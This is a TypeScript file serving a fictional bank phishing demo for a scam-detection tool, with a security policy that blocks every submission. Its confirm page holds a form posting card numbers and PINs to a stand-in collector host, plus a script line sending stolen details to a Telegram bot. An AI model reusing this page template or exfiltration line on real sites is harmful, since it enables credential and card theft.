// A made-up bank for showing what ScamCheck catches. It imitates no real organisation,
// keeps nothing, and tells the browser never to send what is typed.
import http from "node:http";

// Not a number anyone can own. Both pages print it, so the two scams can be linked.
const PHONE = "0800 000 0000";

const HEADERS = {
  "content-type": "text/html; charset=utf-8",
  // form-action 'none' makes the browser itself refuse to submit anything.
  "content-security-policy": "default-src 'none'; style-src 'unsafe-inline'; form-action 'none'",
  "x-robots-tag": "noindex, nofollow",
};

const page = (title: string, body: string) => `<!doctype html>
<html lang="en">
<head><meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1"><title>${title}</title>
<style>
body{margin:0;font-family:system-ui,sans-serif;background:#f4f6fb;color:#14213d}
.demo{background:#ffd166;padding:8px 16px;font-size:13px;text-align:center}
header{background:#1d3557;color:#fff;padding:18px 16px;font-size:22px;font-weight:700}
main{max-width:420px;margin:0 auto;padding:16px}
label{display:block;margin:14px 0 4px}
input{width:100%;box-sizing:border-box;margin-top:9px;padding:12px;font-size:16px;border:1px solid #9aa;border-radius:8px}
.button{display:block;width:100%;box-sizing:border-box;margin-top:18px;padding:14px;background:#c1121f;color:#fff;border:0;border-radius:8px;font-size:16px;text-align:center;text-decoration:none}
footer{margin-top:28px;font-size:13px;color:#555}
</style></head>
<body>
<div class="demo">ScamCheck demo page. Not a real bank. Nothing you type is sent.</div>
<header>Jollypenny Bank</header>
<main>${body}<footer>Customer care: ${PHONE}</footer></main>
</body>
</html>`;

const box = (label: string, name: string, type = "text") =>
  `<label>${label}<input type="${type}" name="${name}" autocomplete="off"></label>`;

export const PAGES: Record<string, string> = {
  "/": page("Account restricted", `<h2>Your account has been restricted</h2>
<p>Unusual activity was found. Verify within 24 hours or your account will be blocked.</p>
<a class="button" href="/signin">Verify my account</a>`),
  "/signin": page("Sign in", `<h2>Sign in to verify</h2>
<form>${box("Account number", "account")}${box("Password", "password", "password")}</form>
<a class="button" href="/confirm">Continue</a>`),
  "/confirm": page("Confirm it is you", `<h2>Confirm it is you</h2>
<form action="https://collect.example.net/grab">${box("Card number", "cardnumber")}${box("Card PIN", "pin", "password")}${box("One-time code", "otp")}
<button class="button">Verify</button></form>
<script>/* What a real scam kit does. The security policy above stops this from ever running. */
const send = (details) => fetch("https://api.telegram.org/botDEMO/sendMessage?text=" + details);</script>`),
  "/gift": page("Christmas reward", `<h2>You have won a Christmas reward</h2>
<p>50,000 naira is waiting. Claim it before midnight.</p>
<a class="button" href="/confirm">Claim my reward</a>`),
};

export const createDemoSite = () =>
  http.createServer((req, res) => {
    const found = req.method === "GET" ? PAGES[(req.url ?? "").split("?")[0]!] : undefined;
    res.writeHead(found ? 200 : 404, HEADERS).end(found ?? "Not found");
  });

if (process.argv[1]?.endsWith("demo/site.js")) {
  createDemoSite().listen(Number(process.env.PORT ?? 8080), () => console.log("demo site listening"));
}
